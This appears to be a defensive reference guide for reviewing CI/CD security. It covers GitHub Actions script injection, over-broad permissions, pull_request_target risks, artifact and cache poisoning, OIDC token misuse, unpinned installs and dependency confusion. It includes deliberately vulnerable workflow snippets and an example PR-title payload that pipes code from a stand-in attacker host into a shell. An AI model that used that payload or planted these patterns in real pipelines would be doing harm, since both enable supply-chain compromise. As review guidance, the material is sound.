# CI/CD and Workflow Patterns

Patterns for GitHub Actions injection, permission abuse, artifact and cache poisoning, unsafe triggers, OIDC tokens, shell script issues, package fetching and dependency confusion.

---

## Table of contents

1. [GitHub Actions code injection](#github-actions-code-injection)
2. [GitHub Actions permission abuse](#github-actions-permission-abuse)
3. [Unsafe workflow triggers](#unsafe-workflow-triggers)
4. [Artifact poisoning](#artifact-poisoning)
5. [Secrets exposure in CI/CD](#secrets-exposure-in-cicd)
6. [Shell script issues](#shell-script-issues)
7. [Vulnerable and unpinned actions](#vulnerable-and-unpinned-actions)
8. [Cache poisoning](#cache-poisoning)
9. [OIDC tokens in jobs that run untrusted code](#oidc-tokens-in-jobs-that-run-untrusted-code)
10. [Provenance is not integrity](#provenance-is-not-integrity)
11. [Install scripts and unpinned package runners](#install-scripts-and-unpinned-package-runners)
12. [Dependency confusion](#dependency-confusion)

---

## GitHub Actions code injection

User-controlled input from PR titles, branch names, commit messages, issue bodies, or discussion comments injected into `run:` steps or action inputs that execute shell commands.

### Dangerous patterns

**Direct injection in `run:` blocks:**
```yaml
# VULNERABLE: PR title injected into shell
run: echo "PR: ${{ github.event.pull_request.title }}"

# VULNERABLE: issue body
run: echo "${{ github.event.issue.body }}"

# VULNERABLE: commit message
run: echo "${{ github.event.head_commit.message }}"

# VULNERABLE: branch name
run: echo "${{ github.head_ref }}"
```

An attacker sets a PR title like `"; curl evil.com/pwn | sh; #` and the shell executes it.

### Dangerous expression contexts
Any `${{ }}` expression containing attacker-controlled data in a `run:` step:
- `github.event.pull_request.title`
- `github.event.pull_request.body`
- `github.event.issue.title`
- `github.event.issue.body`
- `github.event.comment.body`
- `github.event.review.body`
- `github.event.discussion.title`
- `github.event.discussion.body`
- `github.head_ref`
- `github.event.head_commit.message`
- `github.event.commits[*].message`
- `github.event.pages[*].page_name`

### Safe alternative
Set the value as an environment variable (shell handles escaping):
```yaml
env:
  PR_TITLE: ${{ github.event.pull_request.title }}
run: echo "$PR_TITLE"
```

---

## GitHub Actions permission abuse

### Overly broad permissions
```yaml
# VULNERABLE: write-all when only contents read is needed
permissions: write-all

# VULNERABLE: default permissions not restricted
# (no permissions: key at all -- inherits repo defaults, often broad)
```

### Missing least-privilege
- Workflow has `contents: write` but only reads files.
- `pull-requests: write` granted to steps that don't need it.
- `id-token: write` granted unnecessarily (enables OIDC token minting).
- Job-level permissions not set when workflow-level is broad.

### Best practice
Set `permissions: {}` at workflow level, then grant minimally per job:
```yaml
permissions: {}
jobs:
  build:
    permissions:
      contents: read
```

---

## Unsafe workflow triggers

### `pull_request_target`
Runs in the context of the **base** branch with **write** permissions, but can check out the PR's head (attacker-controlled code).

```yaml
# DANGEROUS: checks out attacker's code with base branch permissions
on: pull_request_target
steps:
  - uses: actions/checkout@v4
    with:
      ref: ${{ github.event.pull_request.head.sha }}
  - run: npm install  # executes attacker's package.json scripts
```

### `workflow_run`
Triggered by another workflow's completion. If the triggering workflow is `pull_request` (from a fork), `workflow_run` still gets write access and secrets.

### `issue_comment` / `issues`
Triggered by external users. If the workflow runs code based on issue content, it can be injected.

---

## Artifact poisoning

### Unsafe artifact consumption
```yaml
# DANGEROUS: downloading and executing artifact from untrusted workflow
- uses: actions/download-artifact@v4
  with:
    name: build-output
- run: chmod +x ./build-output/run.sh && ./run.sh
```

Artifacts uploaded by one job/workflow can be tampered with if the uploading workflow runs untrusted code (e.g. from a PR).

### Cross-workflow artifact trust
- Artifact downloaded from a `workflow_run` triggered by a fork PR.
- No integrity check (checksum, signature) on downloaded artifact.
- Artifact name collision: attacker uploads artifact with same name as trusted one.

---

## Secrets exposure in CI/CD

- Secrets printed in logs: `echo ${{ secrets.TOKEN }}` (GitHub masks known secrets, but derived values or partial secrets may leak).
- Secrets passed as command-line arguments (visible in process listing): `curl -H "Authorization: ${{ secrets.TOKEN }}"` in `run:` step is OK (env var), but `run: my-tool --token=${{ secrets.TOKEN }}` exposes in process args.
- Secrets in artifact uploads: build output or logs containing secret values uploaded as artifacts.
- Secrets accessible to forked PR workflows (only applies to `pull_request_target` and `workflow_run`).
- `.env` files with secrets committed or generated and not gitignored.

---

## Shell script issues

For shell scripts (`.sh`, `.bash`) in the repo, especially those called from CI/CD:

- **Command injection**: Variables expanded without quoting in commands: `rm -rf $DIR` vs `rm -rf "$DIR"`.
- **Glob injection**: Unquoted variable expansion where filenames could contain special characters.
- **Eval injection**: `eval "$user_input"` or `eval $(command)` with untrusted input.
- **Curl piped to shell**: `curl url | sh` without integrity verification.
- **Temporary file race**: Using predictable temp file names (`/tmp/myapp.$$`) instead of `mktemp`.
- **Missing `set -euo pipefail`**: Script continues after errors, potentially in an inconsistent state.

---

## Vulnerable and unpinned actions

- **Unpinned actions**: `uses: actions/checkout@main` or `uses: third-party/action@v1` (tag can be moved). Pin to full SHA: `uses: actions/checkout@<sha>`.
- **Known vulnerable actions**: Outdated action versions with known CVEs (check action repo for security advisories).
- **Untrusted third-party actions**: Actions from unknown publishers that execute in the workflow with access to secrets and permissions.
- **Actions with `script` inputs**: Actions that accept and execute user-provided script content.

---

## Cache poisoning

Untrusted code that can write a cache the default branch reads plants files (dependencies, build output) that a release or deploy job later restores and runs.

GitHub gives low-trust triggers (`pull_request_target`, `issue_comment`, `workflow_run`) read-only access to the default branch's cache unless the workflow says otherwise, and `pull_request` caches stay on the PR's merge ref. Flag:

- `cache-mode: write` or `cache-mode: write-only` (workflow or job level) in a workflow on a low-trust trigger that runs PR code, comment-driven commands, or artifacts from a fork's run.
- A trusted-trigger workflow (`push`, `schedule`, `workflow_dispatch`, `repository_dispatch`) that runs untrusted content (a fork's or PR's code, an issue body, a fetched script) and saves a cache.
- Other CI systems where unprotected branches or merge requests share a cache with protected branches.

Not a finding: `actions/cache` or a `setup-*` action's `cache:` input in a workflow that runs only the repository's own code.

Severity: High when a release, publish or deploy job restores the cache; Medium otherwise. CWE-494.

---

## OIDC tokens in jobs that run untrusted code

`permissions: id-token: write` lets any code in the job mint an OIDC token for the job's identity: cloud roles, and npm / PyPI trusted publishing. No stored secret is needed: malware reads the token request credentials from the runner's environment or memory (the 2026 Mini Shai-Hulud npm worm published this way).

Flag `id-token: write`, set on the job or inherited from the workflow, in a job that runs untrusted code: PR code checked out under `pull_request_target`, artifacts from a fork's run under `workflow_run`, or commands taken from comments. A job that runs only the repository's own code and locked dependencies is not a finding.

Severity: High when the token can publish packages or deploy; Medium otherwise. CWE-250 / CWE-522. Fix: build in a job without `id-token: write`, publish from a separate job that runs no untrusted code, and limit the trusted publisher or cloud role to the release branch or environment.

---

## Provenance is not integrity

Provenance (SLSA attestations, `npm publish --provenance`, `actions/attest-build-provenance`) records which workflow and commit built a package, not that the build's inputs were clean. In 2026, malicious npm versions carried valid SLSA Build Level 3 provenance because the victims' own pipelines built them. Do not lower the severity of a cache-poisoning, artifact-poisoning, OIDC or `pull_request_target` finding because the release is attested or signed.

---

## Install scripts and unpinned package runners

- The project's own lifecycle scripts (`package.json` `preinstall` / `install` / `postinstall` / `prepare`, `setup.py`, build hooks) that download and run code without a pinned version or checksum (`curl ... | sh`, fetching a binary): every install runs whatever the URL serves. Medium. CWE-494.
- `npx -y` / `npx --yes`, `uvx`, `pipx run`, `pip install`, or `npm install -g` of a named package without a version, in CI steps, Dockerfiles, Makefiles, scripts, dev-container or agent configs: each run takes the registry's newest release, so a compromised or typosquatted release runs at once. Low; Medium when the step holds secrets, publish credentials or `id-token: write`. CWE-1357.
- Not findings: pinned versions (`npx -y pkg@1.2.3`), installs from a lockfile (`npm ci`, `uv sync --locked`) or hash-pinned requirements, version ranges in a manifest (dependency hygiene), and build steps that compile the project's own code.

---

## Dependency confusion

Class `dependency-confusion`. An internal package name that a public registry can also serve: an attacker publishes the name publicly with a higher version, and builds install it.

- **pip / uv / Poetry:** a private index added with `--extra-index-url` or `extra-index-url` (pip takes the highest version across all indexes), or uv `index-strategy = "unsafe-best-match"`, for packages that exist only on the private index.
- **npm / yarn / pnpm:** an internal package without a scope (`@org/`), or a scope with no `@org:registry=` line in `.npmrc`, resolved through a registry that also serves public packages.
- **Maven / Gradle / NuGet:** internal group or package IDs resolvable from a public repository listed alongside the private one, without Gradle `exclusiveContent` / `content { includeGroup }` filtering or NuGet package source mapping.

Not a finding: extra indexes that are public mirrors (piwheels, a vendor's wheel index) when no internal package names are involved.

Evidence: name the internal package and the configuration line that lets the public registry serve it. Whether the name is already taken on the public registry cannot be checked from source: say so, and use Confidence Medium. Severity: High (code runs on developer machines and in CI). CWE-427. This is integrity, not age: false-positive rule 10 (outdated dependencies) does not apply.
